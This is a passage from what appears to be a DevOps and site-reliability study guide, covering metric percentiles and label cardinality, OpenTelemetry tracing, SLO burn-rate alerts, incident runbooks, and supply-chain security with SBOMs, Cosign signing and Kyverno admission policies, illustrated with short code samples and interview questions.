> **Interactive animation:** `observability-pillars` — rendered by the page script in the HTML version.

> **Diagram:** `p99-average` — Ten Pods, one of them hot: the average of the p99 values is 99 ms, the real p99 is 900 ms. Nine Pods with 1 request/s at 10 ms, one with 1,000 requests/s at 900 ms, bars drawn to scale.

```python
# Why p99 exposes tail latency that mean hides
latencies_ms = [12, 14, 15, 11, 13, 16, 14, 15, 12, 1850]
mean_ms = sum(latencies_ms) / len(latencies_ms)
p90_ms = sorted(latencies_ms)[int(0.9 * len(latencies_ms)) - 1]
max_ms = max(latencies_ms)

print(f"Mean: {mean_ms:.1f}ms | p90: {p90_ms}ms | Max: {max_ms}ms")
# Mean: 197.2ms | p90: 16ms | Max: 1850ms
```

```bash
# PromQL: compute p99 latency per route over the last 5 minutes
# histogram_quantile(0.99, sum by (le, route) (rate(http_request_duration_seconds_bucket[5m])))

# Scrape a local app's Prometheus /metrics endpoint
curl -s http://localhost:8000/metrics | grep "^http_requests_total" | head -3
# http_requests_total{method="GET",route="/orders/:id",status="200"} 1420
# http_requests_total{method="POST",route="/orders",status="201"} 318
# http_requests_total{method="POST",route="/orders",status="500"} 4
```

#### When to Use It & How to Approach Problems with It

1. **Watching a service?** Use RED. **Watching a pool, disk or CPU?** Use USE.
2. **Latency across many Pods?** Add up the histogram buckets first, then take the percentile. Never average p99 values.
3. **p99 sits flat at the top bucket?** Extend the buckets, because the real value may be much higher.
4. **Before you add a label:** check that its values are few. A user ID or raw URL does not belong there.

- **Strength — fast, cheap fleet-wide visibility** Bounded RED + USE metrics let you spot a degrading rollout across 200 Pods in seconds.
- **Weakness — averages and unnormalized routes lie** Forgetting to normalize `/users/12345` → `/users/:id` is the #1 cause of runaway Datadog/Prometheus bills.

> **Interview**
>
> **What interviewers probe:** "Our Datadog/Prometheus bill tripled right after your team deployed a new endpoint. What is the first thing you check?" Check for **high-cardinality metric tags/labels** — almost always someone put a `user_id`, `order_id`, `request_id`, or raw URL path containing UUIDs into a metric label.

### Questions

1. Why can't you average the p99 latencies of 10 Pods?

Why can't you average the p99 latencies of 10 Pods to get the fleet-wide p99 latency?

#### 1. Sum Histogram Buckets First **Percentiles do not average**

Percentiles are not mathematically additive or averageable! If 9 idle Pods have 1 request/sec at 10 ms p99 and 1 hot Pod has 1,000 requests/sec at 900 ms p99, averaging the ten p99s gives 99 ms when almost every real user is experiencing 900 ms. You must sum the raw **histogram buckets** across all Pods first, then compute `histogram_quantile(0.99, ...)` on the aggregated distribution.

```javascript
const series = (labels) => Object.values(labels).reduce((a, b) => a * b, 1);

const base = { method: 3, route: 10, status: 5 };
console.log(series(base));                                 // 150
console.log(series({ ...base, le: 12 }));                  // 1800      a histogram has one series per bucket
console.log(series({ ...base, user_id: 50000 }));          // 7500000   one label ruins it
```

```python
safe_series = 3 * 10 * 5          # 3 methods * 10 routes * 5 status codes
bad_series = safe_series * 50000  # adding 50,000 user_ids as a label!
print(f"Safe series: {safe_series} | With user_id label: {bad_series:,}")
# Safe series: 150 | With user_id label: 7,500,000
```

2. The p99 line is flat at 2.5 s while users wait 20 s. Why?

The dashboard shows a p99 latency of exactly `2.5 s`, as a perfectly flat line, for days. Customers report waits of 20 seconds and more. The histogram has the buckets `0.1, 0.25, 0.5, 1, 2.5`. Why is the line flat, and why is it wrong?

#### 1. Extend the Histogram Buckets **Means 2.5 s or more**

1. **A classic histogram counts per bucket.** The highest limit is 2.5 s. Everything slower falls into the last bucket, `+Inf`, which has no upper end.
2. **When the quantile falls into `+Inf`**, Prometheus cannot interpolate. It returns the highest known limit: 2.5. So the value means "2.5 seconds **or more**".
3. **How to recognise it**: a flat line at a value that is exactly a bucket limit.
4. **Fix**: add buckets above, up to your timeout (5, 10, 30), and put limits close to your target. If the SLO says 300 ms, there must be a bucket limit at exactly 0.3. Or switch to native histograms.
5. **The opposite error exists too**: with wide buckets, a p99 "of 1.9 s" can be anything between 1 and 2.5 s.

```javascript
// Cumulative counts, as in the _bucket series: how many requests took at most "le" seconds
const quantile = (q, buckets) => {
  const rank = q * buckets.at(-1).count;
  const i = buckets.findIndex((b) => b.count >= rank);
  if (buckets[i].le === Infinity) return buckets[i - 1].le;           // no upper end: return the last limit
  const lower = i ? buckets[i - 1] : { le: 0, count: 0 };
  const part = (rank - lower.count) / (buckets[i].count - lower.count);
  return lower.le + (buckets[i].le - lower.le) * part;                // straight line inside the bucket
};

const ok = [[0.1, 600], [0.25, 900], [0.5, 980], [1, 995], [2.5, 1000], [Infinity, 1000]];
const slow = [[0.1, 600], [0.25, 850], [0.5, 900], [1, 920], [2.5, 940], [Infinity, 1000]];
const b = (rows) => rows.map(([le, count]) => ({ le, count }));

console.log(quantile(0.99, b(ok)).toFixed(2));     // 0.83
console.log(quantile(0.99, b(slow)).toFixed(2));   // 2.50      6% of the requests were slower than this
```

> **Interactive animation:** `q-37-flat-p99`

<a id="38-tracing-otel"></a>

## 38. Observability II: Distributed Tracing & OpenTelemetry

### Theory

- **Standard** `OpenTelemetry (OTel)` <!-- great -->
- **Header** `traceparent (W3C Trace Context)` <!-- great -->
- **Sampling** `head vs tail sampling` <!-- good -->

When a checkout request hops through `gateway → orders → inventory → postgres → stripe` and takes 2.4 seconds, logs from five separate services cannot easily tell you *which hop* waited on what. **Distributed tracing** assigns one `trace_id` to the incoming request and creates a timed **span** for every network call, DB query, or queue job along the way, linked by `parent_span_id` into a waterfall flamegraph.

> **Diagram:** `trace-waterfall` — One `trace_id` shows which hop took the 2.4 seconds (example timings). gateway 2400 ms → orders 2320 ms → inventory 260 ms → postgres 180 ms; stripe 1900 ms is the slow hop.

**OpenTelemetry (OTel)** is the vendor-neutral standard SDK and Collector protocol (`OTLP`) so you instrument your application *once* and export traces, metrics, and logs to Jaeger, Tempo, Honeycomb, or Datadog without rewriting app code. Because tracing 100% of requests at 10,000 RPS is expensive, production systems use **head sampling** (sample 1–5% at entry) or **tail sampling** in the OTel Collector (keep 100% of *errors* and *slow requests > 500 ms*, and 1% of normal fast traffic).

> **Analogy** 🛂
>
> **Picture it — a passport stamped at every border crossing**
>
> Each request carries a passport (`traceparent` HTTP header). Every service it visits stamps entry time, exit time, and outcome (`span`) so you can reconstruct the exact itinerary and see which customs desk held the traveller up for two seconds.

> **Interactive animation:** `trace-spans` — rendered by the page script in the HTML version.

```python
# W3C traceparent header: version-trace_id-parent_span_id-flags
trace_id = "4bf92f3577b34da6a3ce929d0e0e4736"
parent_span = "00f067aa0ba902b7"
traceparent = f"00-{trace_id}-{parent_span}-01"

parts = traceparent.split("-")
print("traceparent:", traceparent)
# traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01
print("Sampled flag:", parts[3] == "01")   # Sampled flag: True
```

#### When to Use It & How to Approach Problems with It

1. **One slow request across several services?** Open its trace and find the longest span.
2. **A trace breaks at a queue?** Put the trace context into the message headers and read it in the worker.
3. **Tracing everything costs too much?** Tail sampling keeps errors and slow traces. Head sampling decides too early for that.
4. **Starting out?** Use OpenTelemetry, and keep the trace ID in your structured logs, as in [topic 37](#37-logs-metrics).

- **Strength — instant N+1 query and fan-out diagnosis** Opening one slow trace immediately reveals 47 sequential SQL queries or a missing timeout on a downstream call.
- **Weakness — broken context propagation splits traces in half** If your service spawns a background thread, publishes to Kafka/SQS, or forgets to pass `traceparent` on an outbound HTTP client, the trace breaks into disconnected fragments.

> **Warning**
>
> **Inject `trace_id` into every structured JSON log line.** That single field lets you click straight from a failing log error into the full distributed waterfall trace across all microservices.

#### Instrumenting a Node.js service

1. **Start without code changes.** The auto-instrumentation package patches the usual libraries (HTTP, Express, `pg`, Redis, Kafka). It must be loaded before your app.
2. **Configure with environment variables**, so the image stays the same in every environment.
3. **Add your own spans only where they answer a question**, for example around a price calculation. Put business values on spans as attributes (`order.id`), but no personal data.
4. **Send to a Collector, not directly to a vendor.** The Collector removes sensitive attributes, samples, retries, and lets you change the vendor in one place.
5. **Tail sampling needs all spans of a trace in one place.** With several Collectors, put a first layer in front that sends all spans with the same `trace_id` to the same second-layer Collector.

```bash
npm install @opentelemetry/api @opentelemetry/auto-instrumentations-node

export OTEL_SERVICE_NAME=orders-api
export OTEL_EXPORTER_OTLP_ENDPOINT=http://otel-collector:4318
export OTEL_TRACES_SAMPLER=parentbased_traceidratio OTEL_TRACES_SAMPLER_ARG=0.1   # keep 10%
node --require @opentelemetry/auto-instrumentations-node/register dist/server.js
```

### Questions

1. Why prefer tail-based sampling over 1% head-based sampling?

Why do high-traffic teams prefer tail-based sampling in the OpenTelemetry Collector over simple 1% head-based sampling?

#### 1. Decide After the Outcome **Keeps errors and slow traces**

With 1% head sampling, the decision to drop a trace is made *before* you know whether the request will succeed or fail — meaning you throw away 99% of your rare 500 errors and p99 latency spikes! Tail-based sampling buffers spans briefly in the Collector, keeps **100% of traces containing an error or high latency**, and samples only the boring `200 OK` fast traces down to 1%.

```python
def keep_trace(trace):
    if trace["has_error"] or trace["duration_ms"] > 500:
        return True
    return trace["id"] % 100 == 0  # 1% of healthy fast traces

samples = [
    {"id": 17, "has_error": True, "duration_ms": 40},
    {"id": 18, "has_error": False, "duration_ms": 820},
    {"id": 19, "has_error": False, "duration_ms": 35},
]
for t in samples:
    print(f"Trace {t['id']} -> keep={keep_trace(t)}")
# Trace 17 -> keep=True
# Trace 18 -> keep=True
# Trace 19 -> keep=False
```

2. Connect the worker's traces to the request across a queue

A trace shows `POST /orders` with all its database calls, 180 ms, everything green. The confirmation e-mail is sent by a worker that reads a queue. The worker has traces too, but they are separate: each starts with its own `trace_id`. How do you connect them, and why does it work for HTTP by itself?

#### 1. Carry Context in Message Headers **Queues pass no context**

1. **Context travels with the call.** Inside one process the SDK keeps the current span in an async context. For HTTP the instrumentation writes the header `traceparent` on the way out and reads it on the way in. That is why HTTP "just works".
2. **A queue message has no automatic header.** Nobody copied the context into the message, so the worker finds nothing and starts a new trace.
3. **Fix**: write the context into the message headers when you send (`propagation.inject`) and read it when you receive (`propagation.extract`). Many Kafka and AMQP instrumentations do it for you; for SQS or your own database queue check it.
4. **When not to make it a child**: if one worker run handles 500 messages from 500 traces, it cannot have 500 parents. Use a *span link* to each producer instead.

```javascript
import { context, propagation, trace } from "@opentelemetry/api";
import { NodeSDK } from "@opentelemetry/sdk-node";

new NodeSDK({ serviceName: "orders" }).start();          // sends spans to OTEL_EXPORTER_OTLP_ENDPOINT
const tracer = trace.getTracer("orders");
const queue = [];

// Producer: copy the trace context into the message headers
const producer = tracer.startActiveSpan("POST /orders", (span) => {
  const headers = {};
  propagation.inject(context.active(), headers);         // writes "traceparent"
  queue.push({ headers, orderId: 4201 });
  span.end();
  return span.spanContext();
});

// Consumer, normally another process: continue the trace from the headers
const message = queue.shift();
const parent = propagation.extract(context.active(), message.headers);
const consumer = tracer.startActiveSpan("send-confirmation", {}, parent, (span) => {
  span.setAttribute("order.id", message.orderId);
  span.end();
  return span.spanContext();
});

console.log(Object.keys(message.headers));                                    // [ 'traceparent' ]
console.log(consumer.traceId === producer.traceId);                           // true
console.log(message.headers.traceparent.split("-")[2] === producer.spanId);   // true
```

> **Interactive animation:** `q-38-queue-trace`

<a id="39-slos-alerting"></a>

## 39. SLIs, SLOs, Error Budgets & Burn-Rate Alerting

### Theory

- **SLI** `measured user-facing ratio` <!-- great -->
- **SLO** `target (e.g. 99.9% over 30d)` <!-- great -->
- **Error budget** `100% - SLO (43.2 min/mo)` <!-- good -->
- **Alert rule** `page on symptoms, not CPU` <!-- great -->

100% reliability is the wrong target for almost every software product — chasing the last 0.001% freezes feature delivery and costs 10x more infrastructure. Site Reliability Engineering (SRE) replaces vague "keep it up" goals with three concrete numbers:

1. **SLI (Service Level Indicator)**: The user-facing ratio you measure (e.g., `good_requests / total_requests`, where "good" means non-5xx and `< 300 ms`).
2. **SLO (Service Level Objective)**: Your internal reliability target over a rolling window (e.g., `99.9%` over 30 days).
3. **Error Budget**: `100% - SLO` (`0.1%` = **43.2 minutes** of full downtime per 30 days). While you have budget left, ship features rapidly; if an outage burns through your budget, pause risky launches and invest in reliability until the budget recovers.

Alert on **SLO burn rate** (symptoms users feel), not raw infrastructure causes ("CPU > 80%"): if errors arrive 14.4 times faster than the budget allows, one hour uses up 2% of the whole month's budget, so page the on-call engineer immediately; if CPU is 85% while latency and error rate are normal, nobody should wake up at 3 AM.

> **Analogy** 💳
>
> **Picture it — a monthly spending budget**
>
> Your SLO is your savings goal; your error budget is the monthly allowance you are *allowed* to spend on experiments, deploys, and minor hiccups. A burn-rate alert is your bank texting you: "At this rate, you'll spend your entire month's budget before lunch."

> **Interactive animation:** `error-budget` — rendered by the page script in the HTML version.

> **Diagram:** `burn-rate` — How long a 30-day budget lasts at different burn rates. 1× → 30 days; 3× → 10 days; 6× → 5 days; 14.4× → 50 hours. Bars drawn to scale with the reaction: nothing, ticket, page, page.

```python
# Compute 30-day error budget in minutes for common SLO tiers
days_30_mins = 30 * 24 * 60
for slo in (99.0, 99.9, 99.95, 99.99):
    budget_mins = days_30_mins * (1 - slo / 100)
    print(f"SLO {slo:>6.2f}% -> error budget = {budget_mins:>6.2f} min / 30d")
# SLO  99.00% -> error budget = 432.00 min / 30d
# SLO  99.90% -> error budget =  43.20 min / 30d
# SLO  99.95% -> error budget =  21.60 min / 30d
# SLO  99.99% -> error budget =   4.32 min / 30d
```

#### When to Use It & How to Approach Problems with It

1. **Start from the user:** pick an SLI such as good requests divided by all requests, then set the SLO.
2. **Also selling an SLA?** Keep the internal SLO stricter, so you get a warning before refunds.
3. **An alert on high CPU?** Page on error budget burn instead. Users feel errors and delay.
4. **Budget gone without a page?** Add an alert for slow burns too, not only for fast ones.

- **Strength — ends alert fatigue and aligns product with engineering** Product managers and engineers share one objective currency for deciding when to ship fast vs harden systems.
- **Weakness — requires clean user-facing SLIs** Measuring only load-balancer 200s misses silent failures where a page returns `200 OK` with an empty JSON body.

> **Warning**
>
> **Every single paging alert must be actionable and linked to a runbook.** If an alert fires three times in a week and the engineer just clicks "Acknowledge" and goes back to sleep, delete or tune the alert — noisy alerts guarantee a real outage gets ignored.

#### Two windows for one alert

A single window has a weakness. With only one hour, the alert keeps ringing for up to an hour after the problem is fixed. With only five minutes, every short peak wakes somebody. The usual solution asks both questions at once: "Is it serious?" (long window) **and** "Is it still happening?" (short window).

```yaml
groups:
  - name: checkout-slo          # SLO 99.9%, so the allowed error ratio is 0.001
    rules:
      - alert: CheckoutBudgetBurnFast
        expr: |
          job:checkout_errors:ratio_rate1h > (14.4 * 0.001)
          and
          job:checkout_errors:ratio_rate5m > (14.4 * 0.001)
        labels: { severity: page }
        annotations:
          summary: "Checkout burns its error budget 14x too fast (2% of the month in one hour)"
      - alert: CheckoutBudgetBurnSlow
        expr: |
          job:checkout_errors:ratio_rate6h > (6 * 0.001)
          and
          job:checkout_errors:ratio_rate30m > (6 * 0.001)
        labels: { severity: page }
        annotations:
          summary: "Checkout burns its error budget 6x too fast (5% of the month in six hours)"
```

The names such as `job:checkout_errors:ratio_rate1h` are *recording rules*: Prometheus calculates `failed / all` for each window in advance, so the alert stays cheap.

### Questions

1. How do an SLO and SLA differ, and which should be stricter?

What is the difference between an SLO and an SLA, and why should your internal SLO always be stricter than your external SLA?

#### 1. Keep an Internal Safety Margin **Warns before refunds**

An **SLA (Service Level Agreement)** is a legal/business contract with customers that carries financial penalties (refunds/credits) if breached — e.g., `99.9%`. Your internal **SLO** should be stricter (e.g., `99.95%`) so your engineering team gets warned and fixes degradation *before* you ever breach customer contracts or owe refunds.

```javascript
const SLO = 0.999;
const burn = (errorRatio) => errorRatio / (1 - SLO);

// page only if the long AND the short window are too high
const page = ({ ratio1h, ratio5m }) => burn(ratio1h) >= 14.4 && burn(ratio5m) >= 14.4;

console.log(page({ ratio1h: 0.015, ratio5m: 0.02 }));     // true    serious and still going on
console.log(page({ ratio1h: 0.015, ratio5m: 0.0002 }));   // false   serious, but already fixed
console.log(page({ ratio1h: 0.004, ratio5m: 0.05 }));     // false   a short peak
```

```python
slo = 0.999
allowed_err = 1 - slo  # 0.001
current_1h_err = 0.015
burn_rate = current_1h_err / allowed_err
print(f"Burn rate: {burn_rate:.1f}x -> page={burn_rate >= 14.4}")
# Burn rate: 15.0x -> page=True
```

2. The error budget ran out with no page. Which alerts were missing?

Your alert pages at a burn rate of 14.4. At the end of the month the error budget is completely used up, but nobody was ever paged. How is that possible, and which alerts were missing?

#### 1. Alert on Slow Burns Too **Burn rate 2 never pages**

1. **The alert looks only for fast burning.** A constant burn rate of 2 never reaches 14.4, but it uses the 30-day budget in 15 days.
2. **Typical sources of a slow burn**: one broken endpoint with little traffic, one unhealthy Pod out of thirty, a client version that sends invalid requests.
3. **Missing alerts**: a slower and longer window for medium burning (6× over six hours), and a *ticket*, not a page, for a burn rate of 1 over three days. Nobody has to get up for it, but somebody must look at it on a working day.
4. **Also missing**: a weekly look at the remaining budget. The number exists to steer decisions, not only to trigger alarms.

```javascript
const daysLeft = (burnRate, windowDays = 30) => windowDays / burnRate;
for (const r of [1, 2, 6, 14.4]) console.log(`${r}x: ${daysLeft(r).toFixed(1)} days`, r >= 14.4 ? "-> page" : r >= 6 ? "-> page (6 h window)" : "-> ticket");
// 1x: 30.0 days -> ticket
// 2x: 15.0 days -> ticket
// 6x: 5.0 days -> page (6 h window)
// 14.4x: 2.1 days -> page
```

> **Interactive animation:** `q-39-slow-burn`

<a id="40-incidents-postmortems"></a>

## 40. Incident Response, Runbooks & Blameless Postmortems

### Theory

- **Priority #1** `mitigate first, root-cause later` <!-- great -->
- **Roles** `Incident Commander + Comms + Ops` <!-- good -->
- **Postmortem** `blameless, systemic action items` <!-- great -->

Every production system eventually breaks. Great engineering teams are defined not by zero incidents, but by how calmly they **mitigate** and how permanently they **learn**:

1. **Mitigate first, debug second**: If a deploy started 5 minutes before 500s spiked, **roll back immediately** (`kubectl rollout undo` / `git revert` / flip feature flag) *before* spending 40 minutes reading stack traces while customers are down. Capture a heap dump or logs first if needed, then restore service.
2. **Clear roles for serious incidents**: One **Incident Commander (IC)** coordinates and keeps everyone focused; one **Operations Lead** is the only person who changes anything in production; one **Comms Lead** updates status pages and stakeholders every 15–30 minutes so engineers aren't interrupted on Slack. In a small team one person can hold two roles, but say aloud who has which.
3. **Blameless postmortems**: Never write "Jane forgot to run the migration" as a root cause — humans always make mistakes. Ask *"Why did our system allow one human typo to cause an outage?"* and produce concrete systemic fixes (CI checks, guardrails, automated rollbacks, runbook updates).

> **Diagram:** `incident-clock` — Mitigation ends the user pain; the root cause can come later. Started (min 0) → detected (4) → mitigated (19) → resolved (42); MTTD 4 min, MTTR 19 min.

> **Analogy** ✈️
>
> **Picture it — aviation safety investigations**
>
> Airlines don't achieve extraordinary safety by punishing pilots who make errors; they investigate *why* two cockpit switches looked identical, redesign the cockpit so the mistake becomes impossible, and share the lesson with every pilot.

> **Interactive animation:** `incident-timeline` — rendered by the page script in the HTML version.

```python
# Track incident MTTD (detect) and MTTR (mitigate/restore)
timeline_mins = {"started": 0, "detected": 4, "mitigated": 19, "resolved": 42}
mttd = timeline_mins["detected"] - timeline_mins["started"]
mttr = timeline_mins["mitigated"] - timeline_mins["started"]
print(f"MTTD: {mttd}m | MTTR (user impact): {mttr}m")
# MTTD: 4m | MTTR (user impact): 19m
```

#### When to Use It & How to Approach Problems with It

1. **Errors rose just after a deploy?** Roll back first, then diagnose.
2. **Rollback did not help?** Check what really runs against what you expect, and say that the cause is still open.
3. **A serious incident?** Name who coordinates, who changes production and who sends updates.
4. **After it is over:** ask why the system allowed the mistake, not who made it. Better alerts are in [topic 39](#39-slos-alerting).

- **Strength — psychological safety accelerates recovery** When engineers know they won't be blamed for breaking prod, they escalate immediately instead of hiding a mistake for 30 minutes trying to silently fix it.
- **Weakness — postmortems without tracked owners become fiction** Action items sitting in a Google Doc never get done; file them directly in your sprint tracker with an owner and due date.

> **Warning**
>
> **Never write "Be more careful next time" as a postmortem action item.** "Be more careful" is not an engineering control — add a linter rule, a CI gate, a `prevent_destroy` guardrail, or a canary check instead.

#### A runbook that works at 3 AM

A runbook is a short page linked from the alert. The reader is tired and may never have seen this service. Keep it to what this person needs in the first ten minutes:

```text
RUNBOOK  CheckoutBudgetBurnFast                         owner: team-payments
1. What users see    checkout fails or takes longer than 5 s
2. Check first       deploy in the last hour?   dashboard link / deployment list
                     payment provider status    status page link
3. Stop the damage   a) deploy is new       ->  kubectl argo rollouts undo checkout-api
                     b) provider is down    ->  flag "checkout-payment-queue" ON
                     c) database is full    ->  page the database on-call
4. How you know it   error ratio (5 min) below 0.1% for 10 minutes
   worked
5. Escalate          after 20 minutes without improvement: page the team lead
```

Test it like code: let a new colleague follow it during a planned exercise. Every place where they ask a question is a bug in the runbook.

### Questions

1. Errors jump after your deploy. Walk through the first 5 minutes

At 2:14 PM you deploy v2.8.0 of `checkout-api`. At 2:18 PM your SLO burn-rate alert fires: 5xx rate jumped from 0.05% to 8%. Walk through your first 5 minutes.

#### 1. Mitigate Before You Diagnose **Roll back within minutes**

1. **Minute 0–1**: Declare an incident in the team channel, acknowledge the page, and check recent deploys/config changes (v2.8.0 just landed 4 minutes ago).
2. **Minute 1–3**: **Mitigate immediately** — roll back to v2.7.9 (`kubectl rollout undo` or GitOps `git revert`) or flip the release feature flag off.
3. **Minute 3–5**: Watch the 5xx dashboard return to baseline (`0.05%`), post an all-clear status update, and *only now* inspect the captured logs/traces from v2.8.0 to find the root cause and write a regression test.

```python
actions = [
    ("Remind devs to check Terraform plan", False),
    ("Add CI check failing PR if plan contains -/+ on aws_db_instance", True),
    ("Add prevent_destroy = true lifecycle block to prod RDS", True),
]
for item, systemic in actions:
    print(f"[{'SYSTEMIC' if systemic else 'WEAK    '}] {item}")
# [WEAK    ] Remind devs to check Terraform plan
# [SYSTEMIC] Add CI check failing PR if plan contains -/+ on aws_db_instance
# [SYSTEMIC] Add prevent_destroy = true lifecycle block to prod RDS
```

> **Interactive animation:** `q-40-first-five`

2. A rollback did not lower the error rate. What do you check and say?

A deploy at 14:14 seems to cause errors. At 14:20 you roll back to the previous version. At 14:27 the error rate is still 8%. What do you check, and what do you say in the incident channel?

#### 1. Compare Running with Expected **Deploy is likely not alone**

1. **Say it first**: "Rollback finished at 14:20, errors unchanged at 8%, so the deploy is probably not the only cause. Next check: what else changed. Next update at 14:40." This keeps ten people from guessing in ten directions.
2. **Did the rollback really happen?** Look at the version that serves traffic, not at the command. GitOps may have put the new version back ([topic 33](#33-gitops)), or the rollout is stuck.
3. **Is there something the rollback did not undo?** A database migration, a feature flag, a changed ConfigMap or secret, bad data already written to a cache or a queue.
4. **What else changed around 14:14?** Other teams' deploys, a certificate that expired, a quota, a cloud incident, a marketing mail that doubled the traffic. "After" does not mean "because of".
5. **Switch the goal**: if you do not find the cause in a few minutes, reduce the damage in another way: turn off the feature, shed load, move traffic to another region.
6. **For the postmortem**: note 14:27 as the moment when the first theory was wrong. Teams often lose the most time by staying with the first theory.

```bash
kubectl get pods -l app=checkout-api -o custom-columns='POD:.metadata.name,IMAGE:.spec.containers[0].image,START:.status.startTime'
# POD                             IMAGE                                  START
# checkout-api-7d9c5b6f4-2x8kq    ghcr.io/acme/checkout@sha256:7d3e...   2026-12-08T14:15:02Z
# checkout-api-7d9c5b6f4-9mz4t    ghcr.io/acme/checkout@sha256:7d3e...   2026-12-08T14:15:20Z
# Start time 14:15 and not 14:20: these are still the Pods of the bad deploy. The rollback did not take effect.
```

<a id="41-supply-chain-security"></a>

## 41. DevSecOps & Supply-Chain Security

### Theory

- **SCA** `scan lockfiles & images (Trivy / Dependabot)` <!-- great -->
- **SBOM** `CycloneDX / SPDX bill of materials` <!-- good -->
- **Signing** `Cosign keyless OIDC image signatures` <!-- great -->

Your application's own source code is typically only 5–15% of what ships inside your container — the other 85–95% is open-source libraries, transitive dependencies, and OS base packages. **Supply-chain security** ("shifting security left" into CI) ensures you know *what* is inside every image and can prove *who* built it:

1. **Automated vulnerability scanning (SCA + Container Scan)**: Run `trivy` or `grype` in CI against lockfiles and built container images, failing builds on exploitable `CRITICAL` CVEs, and automate weekly dependency updates with Renovate/Dependabot.
2. **SBOM (Software Bill of Materials)**: Generate an inventory (`syft`) of every package and version inside each built image so when the next Log4Shell or XZ-style zero-day hits, you can query in 10 seconds which services are affected.
3. **Cryptographic image signing & admission control**: Sign every image digest in CI using **Sigstore Cosign** (keyless via GitHub OIDC) and configure Kubernetes admission control (for example Kyverno or the Sigstore policy controller) to reject any unsigned image from ever running in production.
4. **Provenance**: a signed statement about *how* the image was built: which repository, which commit, which workflow, on which kind of machine. The framework **SLSA** ("salsa", version 1.2) defines levels for it. A signature alone says "someone with this identity signed it"; provenance lets you demand "built from `main` of this repository by this workflow".

> **Analogy** 💊
>
> **Picture it — tamper-evident seals and ingredient labels on medicine**
>
> The **SBOM** is the full ingredients list so you immediately know if a recalled ingredient is inside. The **Cosign signature** is the tamper-evident seal proving the bottle came straight from your verified factory (CI on `main`), not a stranger's garage.

> **Interactive animation:** `supply-chain` — rendered by the page script in the HTML version.

> **Diagram:** `verify-before-run` — Every hand-off carries a proof that the next step checks. Source (reviewed commit) → CI build (provenance + SBOM + signature for one digest) → registry → admission check: right repository, right workflow, digest matches → Pod runs; anything else is refused.

```bash
# 1. Generate an SPDX Software Bill of Materials (SBOM) for your image
syft ghcr.io/acme/orders@sha256:7d3e9f8c... -o spdx-json > sbom.spdx.json

# 2. Sign the image digest keyless using CI's OIDC identity
cosign sign --yes ghcr.io/acme/orders@sha256:7d3e9f8c...
# 3. Verify: the identity must be exactly your workflow on main, not "anything on GitHub"
cosign verify ghcr.io/acme/orders@sha256:7d3e9f8c... \
  --certificate-identity="https://github.com/acme/orders/.github/workflows/release.yml@refs/heads/main" \
  --certificate-oidc-issuer="https://token.actions.githubusercontent.com"
# Verification for ghcr.io/acme/orders@sha256:7d3e9f8c... --
# The following checks were performed on each of these signatures:
#   - The cosign claims were validated
#   - The code-signing certificate was verified using trusted certificate authority certificates

# With GitHub's own attestations (the attest step in topic 30) one command checks the provenance
gh attestation verify oci://ghcr.io/acme/orders@sha256:7d3e9f8c... --repo acme/orders
```

#### When to Use It & How to Approach Problems with It

1. **A new flaw is in the news?** Search your SBOMs to find the affected services.
2. **Adding a scan to CI?** Scan lockfiles and built images, and fail on exploitable critical CVEs.
3. **Only your builds may run?** Sign each digest and let admission control reject the rest.
4. **A third-party CI tool turns bad?** Pinned SHAs and jobs with few secrets limit the damage. See [topic 30](#30-github-actions-deep).

- **Strength — blocks compromised or rogue images at the cluster gate** Even if someone gains registry push access, Kubernetes refuses to schedule an image that wasn't built and signed by your verified `main` CI workflow.
- **Weakness — CVE alert fatigue if you block on unfixable low-severity issues** Blocking PRs on `LOW`/`MEDIUM` CVEs with no upstream patch stalls engineering; fail CI only on `CRITICAL`/`HIGH` CVEs with a known fix (`--ignore-unfixed`), and use slim/distroless images to eliminate 90% of OS CVEs upfront.

> **Warning**
>
> **Always sign the immutable `@sha256:...` digest, never a mutable tag like `:1.4.2`.** Signing a tag does not stop an attacker from moving the tag to a malicious image.

#### Refuse everything that is not proven

Signing without checking has no effect. The check belongs into the cluster, at the moment when a Pod is created. With Kyverno it is one object:

```yaml
apiVersion: policies.kyverno.io/v1
kind: ImageValidatingPolicy
metadata:
  name: acme-images-signed-by-ci
spec:
  validationActions: [Deny]              # start with Audit and read the reports first
  matchConstraints:
    resourceRules:
      - apiGroups: [""]
        apiVersions: ["v1"]
        operations: ["CREATE", "UPDATE"]
        resources: ["pods"]
  matchImageReferences:
    - glob: "ghcr.io/acme/*"
  attestors:
    - name: ci
      cosign:
        keyless:
          identities:
            - subject: "https://github.com/acme/orders/.github/workflows/release.yml@refs/heads/main"
              issuer: "https://token.actions.githubusercontent.com"
  validations:
    - expression: >-
        images.containers.map(image, verifyImageSignatures(image, [attestors.ci])).all(e, e > 0)
      message: "The image must be signed by the release workflow on main"
```

1. **Order of introduction**: first sign in CI, then check with `Audit`, then switch to `Deny`. In the other order nothing can be deployed.
2. **Plan the emergency**: when the policy controller is down, are Pods refused or allowed? Decide it on purpose and write it into a runbook.
3. **Know what is not covered**: the policy above speaks only about your own images. Decide separately about images from outside: allow only your registry mirror ([topic 19](#19-registries-digests)).

### Questions

1. How do SBOMs show in minutes whether a new flaw affects you?

A new critical vulnerability is announced in `openssl 3.0.12`. How does an organization with SBOMs find out in minutes whether it is affected, and why does it take days without them?

#### 1. Query the SBOM Index **Seconds instead of days**

With SBOMs stored per deployed image digest, you query your SBOM index for `openssl==3.0.12`, get the exact list of affected services in seconds, bump the base image in their Dockerfiles, and let CI rebuild, re-scan, sign, and roll out cleanly. Without SBOMs, engineers have to manually inspect 40 repositories and SSH/exec into clusters guessing which containers include OpenSSL.

```javascript
// One SBOM per deployed digest, reduced to what the question needs
const deployed = [
  { service: "orders", packages: { openssl: "3.0.12", express: "5.1.0" } },
  { service: "billing", packages: { openssl: "3.0.15", express: "5.1.0" } },
  { service: "gateway", packages: { openssl: "3.0.9" } },
  { service: "reports", packages: { zlib: "1.3.1" } },
];
const num = (v) => v.split(".").map(Number);
const lessThan = (a, b) => {
  const [x, y] = [num(a), num(b)];
  const i = x.findIndex((n, k) => n !== y[k]);
  return i >= 0 && x[i] < y[i];                       // compares numbers: "3.0.9" is older than "3.0.12"
};
// Fixed in 3.0.13: everything older is affected, not only 3.0.12
console.log(deployed.filter((d) => d.packages.openssl && lessThan(d.packages.openssl, "3.0.13")).map((d) => d.service));
// [ 'orders', 'gateway' ]
```

```python
sbom = [
    {"service": "orders", "packages": {"openssl": "3.0.12", "fastapi": "0.115.6"}},
    {"service": "billing", "packages": {"openssl": "3.0.15", "fastapi": "0.115.6"}},
